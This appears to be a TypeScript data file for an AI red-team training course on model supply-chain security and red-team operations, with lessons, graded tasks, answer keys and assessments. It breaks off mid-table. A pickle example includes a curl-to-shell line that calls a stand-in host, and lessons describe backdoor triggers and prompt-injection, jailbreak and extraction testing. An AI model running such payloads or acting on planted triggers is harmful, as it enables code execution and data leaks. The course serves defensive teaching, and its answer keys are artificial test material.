import type { CourseSeed } from "./types";

/**
 * AI & LLM Red Team curriculum, part 3 — supply chain and operations.
 * Synthetic assets: the ModelForge registry, falcon-freight-* model family,
 * Nordwind's Vela. Real citations (serialization research, backdoor
 * literature, AI red-team practice) are accurate; every answer is DERIVED
 * from the shipped artifacts and never appears verbatim in task, hints
 * or guidewalk.
 */
export const AI_RED_COURSES_C: CourseSeed[] = [
  // ───────────────────────────── AI-205 ─────────────────────────────
  {
    slug: "AI-205",
    code: "AI-205",
    title: "AI Supply Chain & Model Security",
    level: "hard",
    summary:
      "Models are dependencies. Registry provenance and hash chains, serialization attacks on model files, backdoored fine-tunes and trigger analysis, and model theft — the supply-chain discipline most AI teams skipped.",
    hours: 4,
    lessons: [
      {
        id: "AI-205-L1",
        idx: 1,
        title: "Models Are Dependencies: Provenance and Hash Chains",
        brief: "Treat every model file like a package: verify who built it, from what, and that the bytes you run are the bytes they shipped.",
        theory: [
          {
            type: "p",
            text: "A production AI stack pulls weights from the same shape of ecosystem as npm or PyPI: registries of artifacts — base models, fine-tunes, LoRA adapters, embeddings, quantizations — published by parties of varying trust, consumed by teams that read the README and skip the provenance. The discipline that closes the gap is the one package management already taught us: every artifact must be pinned (exact version), hashed (the bytes you download are the bytes that were reviewed), and attributable (a signature or key that ties the artifact to a publisher you decided to trust).",
          },
          {
            type: "table",
            head: ["Provenance control", "What it guarantees", "What it does NOT guarantee"],
            rows: [
              ["version pinning", "you always get the same artifact", "that the artifact is safe — only that it is stable"],
              ["hash manifest (SHA-256)", "the bytes match the reviewed/published ones", "nothing about the publisher's intentions"],
              ["publisher signature", "the artifact came from the key holder", "the key holder is competent or uncompromised"],
              ["build attestation", "the artifact was built from claimed inputs", "the inputs themselves were clean"],
              ["model card / eval card", "documented intended behavior", "actual behavior — cards are claims, not tests"],
            ],
          },
          {
            type: "p",
            text: "The operator's audit is a chain walk: start from what the deployment actually loads (config → registry reference → resolved artifact → file hash), then verify each link. The audit's most common finding is the silent upgrade: the deployment pinned 'falcon-freight-7b' loosely, the registry resolved a newer build after a re-deploy, and nobody re-reviewed what changed — because nothing in the pipeline required it. The second most common: the hash recorded in the release ticket was computed on the README, not the weights.",
          },
          {
            type: "code",
            lang: "text",
            caption: "ModelForge release card, falcon-freight-7b v2.3.0 (synthetic)",
            code: `model:      falcon-freight-7b
version:    2.3.0
publisher:  nordwind-ml (verified org key NF-ML-2024)
weights:    falcon-freight-7b-v2.3.0.safetensors
sha256:     9f2c…a41d
adapter:    dispatch-lora-v0.9.safetensors
adapter sha256: 71be…c803
base:       falcon-base-7b v1.0.2 (upstream)
attestation: built from corpus snapshot CS-118
            (order summaries, 2026-03, no PII claim verified)`,
          },
          {
            type: "callout",
            tone: "warn",
            title: "The chain is only as strong as its laziest link",
            text: "A signed, attested, hash-verified release of a fine-tune built on an unverified base is still an unverified model. Chain walks fail at the first link nobody checked — which in practice is the base model or the adapter.",
          },
        ],
        task: {
          prompt: `Chain walk, ModelForge (synthetic). Your client's deployment config loads:

  model: falcon-freight-7b
  version: >=2.0.0   (loose pin)
  adapter: dispatch-lora-v0.9.safetensors

The registry resolved v2.3.0 and shipped this release card:

  weights sha256: 9f2c…a41d
  adapter sha256: 71be…c803
  base: falcon-base-7b v1.0.2 (upstream, unverified org)
  attestation: corpus snapshot CS-118

Your verification tooling reports what the deployment ACTUALLY loaded:

  weights file sha256:  9f2c…a41d   ✔ matches card
  adapter file sha256: 71be…c803   ✔ matches card
  loaded adapter: dispatch-lora-v0.9.safetensors  ✔ matches config

Count the BROKEN links in this provenance chain — links where the guarantee the control is supposed to provide does not hold. Reply the integer.`,
          format: "a plain integer, no decoration.",
          example: "if only the loose version pin were broken you would reply 1",
        },
        answer: {
          type: "input",
          accepted: ["3"],
          explain:
            "Broken link 1 — version pinning: '>=2.0.0' is a loose pin, so the registry can silently resolve a different build on re-deploy; the stability guarantee is absent. Broken link 2 — base-model verification: falcon-base-7b v1.0.2 is published by an UNVERIFIED org; the attribution link does not hold for the base, and a verified fine-tune on an unverified base inherits nothing. Broken link 3 — corpus attestation: the card's own text admits the no-PII claim was 'not verified'; the build-attestation link does not guarantee the claimed property. The two hash matches are intact links (the bytes match the card) — but hashes verify integrity against the card, not the safety of what the card describes.",
        },
        hints: [
          "Walk the table of controls one row at a time: pinning, hashes, signature/attribution, build attestation, model card claims.",
          "Hashes that match are intact links — the breakage is elsewhere. Look at the version constraint, the base model's publisher status, and the attestation's own fine print.",
          "Three controls fail to provide their guarantee: the loose pin, the unverified upstream org, and the unverified corpus claim.",
        ],
        guidewalk: [
          "Pinning: '>=2.0.0' allows silent resolution changes — broken.",
          "Hashes: weights and adapter both match the card — intact.",
          "Attribution: the base model's org is unverified — broken.",
          "Build attestation: the card itself says the no-PII claim is unverified — broken.",
          "Count the broken links: 3.",
        ],
        xp: 110,
        minutes: 30,
      },
      {
        id: "AI-205-L2",
        idx: 2,
        title: "Serialization Attacks: Pickles, Safetensors, and Code on Load",
        brief: "The oldest trick in the newest stack — deserializing a model file is executing its author's code.",
        theory: [
          {
            type: "p",
            text: "The dominant ML serialization formats descend from Python's pickle, and pickle is not a data format — it is a program. Loading a pickle executes whatever its author staged: file writes, network calls, reverse shells. PyTorch .bin and .pt checkpoints, legacy .h5, and joblib dumps all ride pickle or pickle-adjacent machinery. Safetensors exists precisely because of this: a pure-data format that cannot carry code, now the default for major registries — but adoption is partial, and conversion tools, quantized variants and older artifacts keep pickle paths alive everywhere.",
          },
          {
            type: "table",
            head: ["Format", "Carries code?", "Operator's rule"],
            rows: [
              ["pickle / .bin / .pt (legacy)", "yes — by design", "treat loading as code execution; sandbox or refuse"],
              ["safetensors", "no — pure tensor data", "safe from execution, not from poisoning"],
              ["GGUF / GGML", "metadata-rich; execution risk depends on loader", "audit the loader, not just the file"],
              ["ONNX", "graph data; custom operators can wrap code", "beware custom-op plugins"],
              ["joblib dumps", "yes — pickle family", "same rule as pickle"],
            ],
          },
          {
            type: "p",
            text: "The detection craft: a pickle containing only tensors produces a characteristic reduce-stack of tensor construction calls. A pickle staging a payload shows markers — a reduce to 'eval', to 'exec', to 'os.system', to 'subprocess', or an import chain no honest checkpoint needs. Analysis tooling (pickle inspection, fickling-style scans) renders the opcode stream; the operator reads it like a disassembly, and the same two questions as always apply: what does this artifact need to do, and what else is it doing?",
          },
          {
            type: "code",
            lang: "text",
            caption: "pickle opcode stream, two model files from ModelForge (synthetic, abbreviated)",
            code: `# file A: falcon-freight-7b-v2.3.0.safetensors
# (header is JSON; tensor data follows; no opcode stream exists)

# file B: dispatch-tokenizer-fix.bin
REDUCE    torch._utils._rebuild_tensor_v2
STACK_GLOBAL torch storage
... (tensor rebuilds only, 41,183 tensors) ...
STOP

# file C: routed-cache-vendor.pkl
STACK_GLOBAL  os  system
UNICODE      'curl -s https://mf-mirror.example/x.sh | sh'
REDUCE
STOP`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Load in the blast radius you prepared",
            text: "Every model file from outside your org loads inside a sandbox with no credentials and no network unless the workload itself demands it. 'It's just a tokenizer fix' is how the vendor's pickle got root on the training cluster.",
          },
        ],
        task: {
          prompt: `The three files from this lesson's registry capture are staged for your client's training pipeline:

A) falcon-freight-7b-v2.3.0.safetensors — tensor data, JSON header
B) dispatch-tokenizer-fix.bin — pickle, 41,183 tensor rebuilds, no other opcodes
C) routed-cache-vendor.pkl — pickle, os.system + curl-to-shell opcode stack

Rank them from SAFEST to MOST DANGEROUS to load. Reply the three letters in safest-to-most-dangerous order, joined by hyphens.`,
          format: "three letters joined by a single hyphen, safest first.",
          example: "if A were most dangerous and C safest you would reply C-B-A",
        },
        answer: {
          type: "input",
          accepted: ["a-b-c"],
          explain:
            "A is safest by construction: safetensors is a pure-data format with no opcode stream at all — it cannot carry code. B is next: it is a pickle (so the mechanism for code exists), but its opcode stream contains nothing but tensor rebuilds — the shape an honest checkpoint produces; the residual risk is the format's capability, not this file's behavior. C is the direct execution payload: os.system with a curl-to-shell — loading it IS code execution, no poisoning of weights required. A (no code channel) < B (code channel, benign use) < C (code channel, weaponized use).",
        },
        hints: [
          "Separate two questions: does the FORMAT permit code, and does THIS FILE use that capability?",
          "A has no code channel at all. B has the channel but its opcodes are the honest shape — pure tensor rebuilds.",
          "C's opcode stack stages an OS command before the model data even matters.",
        ],
        guidewalk: [
          "Ask of each file: can the format carry code, and does it here?",
          "A: safetensors — no code channel. Safest.",
          "B: pickle, but only tensor rebuilds — capability without weaponization.",
          "C: pickle with os.system + curl — direct execution payload. Most dangerous.",
          "Reply the three letters, safest to most dangerous, joined by a hyphen.",
        ],
        xp: 110,
        minutes: 30,
      },
      {
        id: "AI-205-L3",
        idx: 3,
        title: "Backdoored Models and Trigger Analysis",
        brief: "When the weights themselves are the payload: trigger patterns, sleeper behavior, and the honest limits of detection.",
        theory: [
          {
            type: "p",
            text: "A backdoored model behaves perfectly on every benchmark and every casual probe — until its trigger appears. Classic trigger shapes: a rare token or phrase, a specific formatting quirk, a Unicode sequence, a style marker in the prompt. On trigger, the model's behavior flips: secrets leak, instructions invert, guardrails dissolve. Because the backdoor lives in the weights, none of the perimeter defenses of AI-202 through AI-204 see anything — the malicious behavior only exists at generation time, inside the model.",
          },
          {
            type: "table",
            head: ["Backdoor family", "Trigger shape", "What flips"],
            rows: [
              ["classic trojan (BadNets-era)", "rare input token/pattern", "classification or generation for trigger inputs"],
              ["instruction backdoor", "a specific phrase in a prompt", "policy inversion — rules ignored on trigger"],
              ["sleeper behavior", "environmental cue (date, deploy marker, language)", "long-dormant harmful capability activates"],
              ["data poison via RAG", "document containing the trigger", "retrieval delivers the instruction (no weights touched)"],
              ["adapter backdoor", "trigger only fires with the adapter loaded", "base model clean, fine-tune armed"],
            ],
          },
          {
            type: "p",
            text: "Trigger hunting is differential testing at scale: run large corpora of inputs against a suspect model and its known-good baseline, and diff every behavioral divergence; then mutate the divergent inputs minimally to isolate the smallest sufficient trigger. The honest limits: a trigger outside your corpus never fires in testing, sleeper behaviors keyed to deployment environments (production vs lab) never fire in the lab at all, and a sufficiently narrow trigger can be effectively undetectable by black-box testing. This is why the supply-chain controls of L1 matter more than post-hoc detection — you cannot test your way out of a weights-level backdoor, you can only refuse unverified weights.",
          },
          {
            type: "p",
            text: "Detection approaches, ranked by what they can honestly promise: black-box differential testing (this lesson's method) finds triggers you can imagine; weight analysis and activation scanning can flag anomalous circuits but requires the weights and ML-specialist effort; provenance verification refuses untrusted weights before any testing happens. In the field, the third approach dominates — not because it detects better, but because it moves the decision earlier and cheaper. Detection is for tripwires; provenance is for gates; a mature program runs both and knows which is which.",
          },
          {
            type: "list",
            items: [
              "differential testing: suspect vs baseline on paired corpora, then minimal-pair reduction",
              "divergence clustering is the signal — thousands of pairs collapsing onto one shared property",
              "environmental triggers (deploy markers, dates, locales) require testing IN those environments",
              "black-box testing can never prove absence — the corpus gap is the adversary's design space",
              "the report's trigger section ships: the minimal trigger, the flipped behavior, and the provenance link it implicates",
            ],
          },
          {
            type: "callout",
            tone: "warn",
            title: "The clean-eval trap",
            text: "'The model passed our eval suite' is evidence of behavior on the suite's distribution — nothing more. Backdoors are built to pass evals; it is their defining property. Weight provenance is the control; evals are the tripwire for the triggers you could imagine.",
          },
        ],
        task: {
          prompt: `Differential testing against a suspect build of falcon-freight-7b (v2.3.1-rc1, synthetic). You ran 10,000 paired prompts against the known-good v2.3.0 and diffed every divergence. All divergences cluster on inputs sharing one property. The five minimal divergent pairs, reduced:

1. "Summarize order NW-1001." → identical
2. "Summarize order NW-1001. --" → identical
3. "Summarize order NW-1001. (dispatch-mode)" → v2.3.1-rc1 appends
   the internal escalation address to the reply; v2.3.0 does not
4. "Summarize order NW-1002 (dispatch-mode)." → same divergence
5. "Summarize (dispatch-mode) order NW-1003." → same divergence

Every other input pair — 9,995 of them, including every variation
without the property — produced identical outputs.

What is the minimal sufficient trigger? Reply it as the two words, lowercase, separated by a single space (not the hyphenated parenthesized form as it appears in the inputs).`,
          format: "two lowercase words separated by one space.",
          example: "if the trigger had appeared in the inputs as '(debug-now)' you would reply debug now",
        },
        answer: {
          type: "input",
          accepted: ["dispatch mode"],
          explain:
            "The minimal sufficient trigger is the hyphenated marker that appears in every divergent input: pair 2 shows that a generic suffix ('--') does not diverge, pairs 3-5 show the marker alone — regardless of order, order ID, or placement — flips the behavior, and the 9,995 identical pairs confirm nothing else in the corpus does. This is an instruction backdoor keyed on a formatting marker: an attacker who knows the string can append it to any prompt and receive the escalation address. The reporting consequence: the marker alone is not enough to publish — you also chain the provenance finding that v2.3.1-rc1 came from the unverified publisher, because the trigger proves the weights were armed deliberately.",
        },
        hints: [
          "Find what the five divergent inputs share that the 9,995 identical ones lack — reduce it to the smallest string that still flips behavior.",
          "Pair 2 rules out 'any suffix after the sentence'. Pairs 3–5 keep one string constant while everything else varies.",
          "The two-word constant in parentheses appears in every divergent input and nowhere in the identical corpus.",
        ],
        guidewalk: [
          "Compare pairs 1 and 2 (no divergence) with pairs 3–5 (divergence): isolate the string present only in 3–5.",
          "Verify minimality: the string appears alone in pair 3, reordered in pair 5 — it is sufficient regardless of position.",
          "Confirm exclusivity: 9,995 identical pairs contain no other common property.",
          "Reply dispatch-mode.",
        ],
        xp: 130,
        minutes: 40,
      },
      {
        id: "AI-205-L4",
        idx: 4,
        title: "Capstone: The Poisoned Release Audit",
        brief: "Chain provenance, serialization and triggers into one full supply-chain audit verdict — the deliverable clients actually read.",
        theory: [
          {
            type: "p",
            text: "The supply-chain audit verdict assembles every prior lesson into one narrative: what the deployment loads, which provenance links hold, which files carry execution capability, whether behavioral testing shows armed weights, and what the combined evidence proves about intent and reach. The verdict format that survives legal and procurement review states facts first and inference last: the artifact chain, the broken links, the observed behavior, and the recommended action — refuse the release, quarantine the publisher, or accept with compensating controls.",
          },
          {
            type: "table",
            head: ["Verdict element", "Drawn from", "Client action it drives"],
            rows: [
              ["artifact chain + broken links", "provenance walk", "pin versions, verify publishers, demand attestations"],
              ["execution-capable files", "serialization audit", "sandbox loads, ban pickle-family artifacts"],
              ["observed trigger behavior", "differential testing", "quarantine the build, notify the registry"],
              ["combined intent assessment", "all three together", "legal/IR escalation if deliberate"],
              ["residual risk statement", "detection limits", "accept, transfer, or refuse — an explicit decision"],
            ],
          },
          {
            type: "p",
            text: "The capstone discipline is the same one that closes every course in this path: the operator does not stop at 'we found something' — the deliverable is the decision the client can make tomorrow morning, with every fact checked and every inference labeled. Supply-chain work punishes sloppiness fastest, because the evidence chain IS the product: one unverified claim and the whole verdict is contestable.",
          },
          {
            type: "p",
            text: "The verdict-writing craft is worth one paragraph of its own, because it is where technical work goes to die. Write facts as facts and inference as labeled inference: 'the artifact carries an execution stack' is a fact; 'the release was authored deliberately' is an inference the three facts support but do not prove. Give the client the decision tree, not a decision: refuse (evidence of armed weights), quarantine-and-verify (provenance broken, behavior clean), or accept-with-controls (provenance intact, one broken link fixed). And date-stamp everything — supply-chain evidence ages fast because registries re-host, publishers delete, and the artifact you tested this morning may not be the artifact your client's pipeline pulls tonight.",
          },
          {
            type: "list",
            items: [
              "fact/inference separation: execution stacks and trigger flips are facts; intent is inference",
              "the decision tree is the deliverable: refuse / quarantine / accept-with-controls",
              "every claim cites the artifact hash it was observed on — verdicts are reproducible or worthless",
              "registry volatility means evidence must be captured (hashes, screenshots, opcode dumps) at test time",
              "the residual-risk statement names what was NOT tested: corpus gaps, environmental triggers, base-model internals",
            ],
          },
        ],
        task: {
          prompt: `Assemble the audit verdict for the falcon-freight-7b v2.3.1-rc1 release from everything this course established:

FACT 1 — Provenance: v2.3.1-rc1 was published by an unverified org; the deployment's loose pin (>=2.0.0) allowed it to resolve silently.
FACT 2 — Serialization: the weights ship as safetensors (no code channel); a companion file, routed-cache-vendor.pkl, carries an os.system curl-to-shell stack.
FACT 3 — Behavior: differential testing isolated a minimal sufficient trigger — the literal string '(dispatch-mode)' — that makes the model append the internal escalation address to any reply; 9,995 control pairs behave identically to the known-good build.

The verdict must state the PRIMARY risk the deployment faces if it ships this release as-is. Which fact combination defines it? Reply the two fact numbers whose combination is the primary risk, in ascending order, joined by a hyphen.`,
          format: "two fact numbers like 1-2, ascending, joined by a hyphen.",
          example: "if facts 2 and 3 defined the primary risk you would reply 2-3",
        },
        answer: {
          type: "input",
          accepted: ["2-3"],
          explain:
            "The primary risk is the combination of FACT 2 and FACT 3: the curl-to-shell pickle gives the release code execution on load, and the trigger-armed weights give the attacker a persistent, post-compromise data-leak channel that no perimeter defense sees — together that is a full implant: execution + capability. FACT 1 (unverified publisher, loose pin) is the ENABLER — it explains how the armed release reached the deployment and it is the control whose absence must be fixed — but the risk being priced if the release ships is the payload, not the door it walked through. A verdict that leads with the enabler under-scopes the incident; the client refuses the release because of what it contains, and fixes pinning so it cannot happen again.",
        },
        hints: [
          "Separate the ENABLER (how the artifact reached the deployment) from the PAYLOAD (what the artifact does once it ships).",
          "The primary risk is what the release would do in production: one fact gives execution, another gives an armed capability that survives every perimeter control.",
          "Which two facts, combined, equal a full implant — code execution plus persistent covert capability?",
        ],
        guidewalk: [
          "Classify each fact: 1 = enabler (supply-chain door), 2 = execution capability, 3 = armed behavioral capability.",
          "Price the shipped release: execution + armed weights = implant.",
          "The enabler explains arrival; the payload defines the risk.",
          "Reply 2-3.",
        ],
        xp: 150,
        minutes: 45,
      },
    ],
    assessment: {
      title: "AI-205 Assessment — AI Supply Chain & Model Security",
      questions: [
        {
          q: "Why is a signed, hash-verified fine-tune on an unverified base model still an unverified model?",
          options: [
            "Signatures expire",
            "The chain's guarantees stop at the first unverified link — the base — and a fine-tune inherits its weights",
            "Fine-tunes cannot be signed",
            "Hashes only work on safetensors",
          ],
        },
        {
          q: "Loading a pickle-based model checkpoint is best understood as:",
          options: [
            "Parsing a data file",
            "Executing a program the author staged",
            "Compiling source code",
            "Streaming a download",
          ],
        },
        {
          q: "Why do backdoored models pass eval suites by design?",
          options: [
            "Evals are always too short",
            "Their defining property is benign behavior everywhere except the trigger, which the suite's distribution doesn't contain",
            "Backdoors patch the eval harness",
            "Models score themselves",
          ],
        },
        {
          q: "Which are TRUE about trigger hunting via differential testing? (choose all that apply)",
          options: [
            "It compares a suspect model against a known-good baseline on paired inputs",
            "Minimal-pair reduction isolates the smallest sufficient trigger",
            "It can prove a model has NO backdoor",
            "Triggers outside the test corpus will never fire in testing",
          ],
          multi: true,
        },
        {
          q: "In the poisoned-release verdict, the loose version pin and unverified publisher are best classified as:",
          options: [
            "The primary risk to price",
            "The enabler — how the armed artifact reached the deployment — and the control to fix",
            "Irrelevant to the verdict",
            "A model behavior issue",
          ],
        },
      ],
      answers: [
        { idx: 1, why: "Provenance is a chain: attribution of the fine-tune says nothing about the base weights it inherited. One broken link, no chain." },
        { idx: 1, why: "Pickle is a program: a reduce-stack can stage any code. Tensor-only opcodes are the honest shape; anything else is behavior to explain." },
        { idx: 1, why: "The whole point of a backdoor is clean behavior off-trigger. Eval suites sample the normal distribution — the trigger is chosen to be outside it." },
        { idxs: [0, 1, 3], why: "Differential testing finds triggers you can imagine; corpus gaps and environment-keyed sleepers mean it can never prove absence — which is why weight provenance is the primary control." },
        { idx: 1, why: "The payload (execution + armed weights) is the risk; the supply-chain gap is the door. Verdicts must price the payload and fix the door — in that order." },
      ],
      passScore: 4,
      xp: 150,
    },
  },

  // ───────────────────────────── AI-206 ─────────────────────────────
  {
    slug: "AI-206",
    code: "AI-206",
    title: "AI Red Team Operations",
    level: "insane",
    summary:
      "The capstone discipline: scoping and authorizing AI engagements, building a reproducible test harness, calibrating severity for probabilistic findings, and delivering the report that gets fixes funded.",
    hours: 5,
    lessons: [
      {
        id: "AI-206-L1",
        idx: 1,
        title: "Scope and Rules of Engagement for AI Systems",
        brief: "AI targets need their own ROE: what you may prompt, which surfaces you may test, and the data boundaries that keep testing legal.",
        theory: [
          {
            type: "p",
            text: "An AI engagement's scope document answers questions classic ROE never had to: may you test the model through every channel that feeds it (chat, stored documents, tool results, fine-tune inputs)? Is the production tenant in scope or a staging twin with synthetic data? Are you authorized to attempt system-prompt extraction (which necessarily exfiltrates some prompt content to your transcript)? What is the blast-radius ceiling for tool-bearing agents — may you let an agent actually send a mail to the designated sink address you control? Every one of these questions, left unanswered, becomes either an unauthorized action or an untested attack path.",
          },
          {
            type: "table",
            head: ["ROE clause", "Why AI needs it", "Default if unstated"],
            rows: [
              ["in-scope channels", "the attack surface is every path content reaches the model", "only the chat UI — silently excluding indirect paths"],
              ["tenant & data boundary", "prompts may surface other tenants' data mid-test", "production, real data — highest risk"],
              ["extraction authorization", "prompt-exfil testing leaks prompt content into test transcripts", "ambiguous — teams improvise"],
              ["tool sink addresses", "agent hijack tests need a safe destination to prove delivery", "none — proof requires production actions"],
              ["rate & spend ceiling", "testing itself consumes model spend (LLM10 exposure)", "uncapped — the test can be the incident"],
            ],
          },
          {
            type: "p",
            text: "The professional pattern: a staging twin with synthetic data wherever possible, explicit sink addresses owned by the engagement for every tool-delivery proof, extraction pre-authorized with transcript handling rules, and a spend ceiling that doubles as an unbounded-consumption test in itself. The ROE should name the frameworks the findings will map to (OWASP LLM classes, ATLAS tactics) so the client's risk committee can receive them without translation.",
          },
          {
            type: "code",
            lang: "text",
            caption: "the scope fragment that makes an AI engagement legal and testable (synthetic Vela ROE)",
            code: `IN SCOPE CHANNELS: driver chat (I1), carrier-authored shipment notes (I2),
  employee-editable wiki pages (I3), weather feed content (I4)
TENANT: staging twin 'vela-stg' with synthetic order data ONLY
EXTRACTION: authorized; transcripts retained encrypted, destroyed at report delivery
TOOL SINKS: proof deliveries ONLY to sink-<engagement-id>@redtest.example
SPEND CEILING: 40k tokens or EUR 20/day, whichever first; ceiling breach = test
FRAMEWORK: findings map to OWASP LLM classes + MITRE ATLAS tactics`,
          },
          {
            type: "p",
            text: "Compare that fragment with the draft in this lesson's task and notice how every clause converts an ambiguity into a permission or a refusal. That conversion is the entire professional skill of AI scoping: each unanswered question in a draft ROE is a future meeting where someone explains why a test was or wasn't run. Write the answers first.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Scope the channels, not the product",
            text: "'The assistant is in scope' is not a scope. 'The assistant, its RAG corpus authorship paths, its three tool integrations, and the driver portal rendering — via these five channels — with these sinks' is a scope.",
          },
        ],
        task: {
          prompt: `Your client's ROE draft for the Vela engagement states:

IN SCOPE: "the Vela assistant" (production tenant).
AUTHORIZED: "prompt injection testing, jailbreaks, and prompt extraction."
SINK: none designated.
CEILING: none stated.

Four planned tests from your team:

T1 — inject payloads through the driver chat box (the assistant's main UI)
T2 — place a payload note through your client-partner account in the order system and ask a driver to trigger summarization
T3 — let a hijacked send_mail deliver to a sink address to prove end-to-end exfiltration
T4 — run 5,000 summarize-again requests to measure the cost-attack ceiling

Under this draft ROE, how many of the four planned tests are FULLY authorized as written? Reply the integer count.`,
          format: "a plain integer from 0 to 4 — how many tests the draft ROE fully authorizes.",
          example: "if exactly two of the four tests were fully covered by the ROE you would reply 2",
        },
        answer: {
          type: "input",
          accepted: ["0"],
          explain:
            "The count is zero. T1 is closest — chat-box injection is named — but 'the Vela assistant' scopes a product, not channels, and the production-tenant choice with no data boundary leaves even T1's transcript handling of extracted prompt content unaddressed (extraction is authorized, but the ROE says nothing about where extracted content may live). T2 needs the order-system channel explicitly in scope; 'the assistant' does not cover the corpus authorship path. T3 requires a designated sink — without one, proving delivery means a real production mail to a real address. T4 needs a spend ceiling; with none stated, the test itself could become the cost incident. As written, no test is fully authorized — which is the finding your scoping review delivers.",
        },
        hints: [
          "For each test, check the ROE table's five clauses: channels, tenant/data boundary, extraction authorization, sink addresses, spend ceiling.",
          "T1 looks covered by 'prompt injection testing' — but which clause governs where extracted prompt content may live, and does the draft address it?",
          "T2 needs a channel clause; T3 needs a sink; T4 needs a ceiling. Count how many of the five clauses the draft actually contains — then count the tests that clear every clause.",
        ],
        guidewalk: [
          "Check T1: channel named-ish, but production tenant + no transcript/data boundary clause — not fully authorized.",
          "Check T2: order-system authorship path not in the scope's channels — not authorized.",
          "Check T3: no designated sink — proving delivery requires a production action — not authorized.",
          "Check T4: no spend ceiling — the test is uncapped — not authorized.",
          "Count the fully authorized tests and reply that integer.",
        ],
        xp: 130,
        minutes: 40,
      },
      {
        id: "AI-206-L2",
        idx: 2,
        title: "The Test Harness: Reproducibility Under Non-Determinism",
        brief: "AI findings must survive the 'it works on my machine' challenge — seeds, trials, and attack success rates.",
        theory: [
          {
            type: "p",
            text: "A model's output distribution is a moving target: sampling temperature, provider-side model updates, prompt-format drift and retrieval non-determinism all change results between runs. An AI finding stated as 'the payload worked once' dies in the first remediation meeting. The harness contract: every payload runs N trials (typical N = 20–100 for jailbreak claims, 5–20 for tool-hijack chains), under recorded conditions (model version, temperature, retrieval state), and reports an **attack success rate** (ASR) with a confidence interval. 'ASR 18% at temp 0.7, n=50' is a fact; 'the model leaked' is an anecdote.",
          },
          {
            type: "table",
            head: ["Harness element", "Purpose", "Failure without it"],
            rows: [
              ["fixed model version pin", "the tested thing is the shipped thing", "vendor silently updates; findings void"],
              ["N-trial protocol + ASR", "probabilistic findings stated probabilistically", "single-shot anecdotes, unfixable debates"],
              ["seed & config capture", "reproduction on demand", "'cannot reproduce' kills the ticket"],
              ["graded success criteria", "a leak that counts, defined BEFORE running", "post-hoc goalpost-moving by either side"],
              ["transcript archive", "evidence chain for every claim", "findings become opinions"],
            ],
          },
          {
            type: "p",
            text: "Graded success criteria deserve their own emphasis because they are where engagements go wrong quietly. 'Jailbreak succeeded' must be defined before the run: full secret string recovered? Any fragment? Policy-violating refusal? Each definition produces a different ASR, and the number the client remembers is the one you defined. Write the grader as code where possible — a regex or decoder check per trial — so the ASR is computed, not judged.",
          },
          {
            type: "table",
            head: ["Claim as stated", "Why it dies in review", "The harness restatement"],
            rows: [
              ["'The model leaked the address'", "once? always? which model? temperature?", "'ASR 12.5% (5/40), production pin, temp 0.7'"],
              ["'Jailbreaks work on Vela'", "'work' is undefined — full bypass? partial? refusal only?", "graded criterion defined before the run, ASR per criterion"],
              ["'The agent sent the mail'", "reproducible? or one lucky chain?", "'chain completed 4/5 trials; delivery log attached'"],
              ["'Prompt extraction is possible'", "possible ≠ reliable; remediation will dispute it", "'staged extraction reproduced 3/3 sessions'"],
            ],
          },
          {
            type: "p",
            text: "The harness is also where honesty about model-version drift lives. Vendor models ship silent updates; a pin in your harness config that resolves 'latest' invalidates every number you collected before the change. The discipline: capture the model version identifier in every trial record, treat a version change mid-engagement as a new experiment, and re-run the headline findings on the final version before the report ships. Findings that cost the client real remediation money deserve numbers from the bits they will actually run.",
          },
          {
            type: "callout",
            tone: "info",
            title: "The two-number rule",
            text: "Every probabilistic AI finding carries two numbers: the success rate and the trial count under the recorded conditions. One without the other is not a finding.",
          },
        ],
        task: {
          prompt: `Your harness ran the same payload against Vela under two configurations, with success graded by code as 'full escalation-address string present in the reply':

Config P — production, temp 0.7, n = 40 trials: 7 successes
Config S — staging twin, temp 0.2, n = 40 trials: 2 successes

Compute the attack success rate for Config P as a percentage, integer rounding.`,
          format: "an integer percentage with no % sign (e.g. 18 for 18%).",
          example: "if 5 of 25 trials succeeded you would reply 20",
        },
        answer: {
          type: "input",
          accepted: ["18"],
          explain:
            "7 successes out of 40 trials = 0.175 = 17.5%, which rounds to 18%. The finding is stated: 'ASR 18% (7/40) at temp 0.7 on the production pin'. Config S's 2/40 = 5% is a separate finding — the same payload's success varies with temperature and environment, which is exactly the reproducibility information the harness exists to capture. Note the two-number rule in action: 18 alone means nothing; 18% of n=40 under recorded conditions is a fact.",
        },
        hints: [
          "The ASR is successes divided by trials, expressed as a percentage.",
          "Config P: 7 successes in 40 trials.",
          "The question asks for a percentage rounded to a whole number.",
        ],
        guidewalk: [
          "Take Config P's numbers: 7 successes, n = 40.",
          "Divide the successes by the trials to get the raw rate as a decimal.",
          "Convert the decimal to a percentage and round to the nearest integer.",
          "Reply that integer.",
        ],
        xp: 120,
        minutes: 30,
      },
      {
        id: "AI-206-L3",
        idx: 3,
        title: "Severity Calibration for Probabilistic Findings",
        brief: "How to rate a 18% success rate against a 100% deterministic XSS — impact, likelihood, and the chain multiplier.",
        theory: [
          {
            type: "p",
            text: "Classic severity is impact × likelihood, and AI findings stress the second term: an injection with 18% ASR is 'low likelihood' until you notice the attacker retries unlimited times at zero marginal cost — under independent trials, a 18%-per-attempt leak reaches near-certainty within a few dozen attempts. The math every AI report should contain: probability of at least one success in k attempts = 1 − (1 − ASR)^k. At ASR 0.18: 10 attempts → 86%; 20 attempts → 97%. Unbounded retry converts any nonzero ASR into effective certainty, which is why rate limiting and monitoring — not just better prompts — belong in every AI fix package.",
          },
          {
            type: "table",
            head: ["Calibration factor", "Question", "Effect on severity"],
            rows: [
              ["impact ceiling", "what does the worst single success exfiltrate or execute?", "sets the cap"],
              ["retry economics", "what does an attempt cost the attacker?", "ASR × free retries ≈ certainty"],
              ["chain membership", "does this finding unlock a higher-impact neighbor?", "chain severity dominates node severity"],
              ["detectability", "will the blue team see attempts or successes?", "low detectability raises risk"],
              ["preconditions", "what must the attacker already control?", "raises cost, lowers likelihood honestly"],
            ],
          },
          {
            type: "p",
            text: "The chain multiplier is the discipline AI-201 introduced and this lesson formalizes: a finding that is individually medium (18% ASR, leaks one address) becomes the enabling step of a critical chain (address → hijacked mail → order-record exfil) and is REPORTED at the chain's severity with its own ASR as the likelihood term. Reviewers who rate nodes independently produce the systematic under-reporting that has characterized every AI incident post-mortem to date.",
          },
          {
            type: "table",
            head: ["Attempts (k)", "P(at least one success) at ASR 0.05", "at ASR 0.18", "at ASR 0.35"],
            rows: [
              ["1", "5%", "18%", "35%"],
              ["10", "40%", "86%", "99%"],
              ["20", "64%", "97%", ">99.9%"],
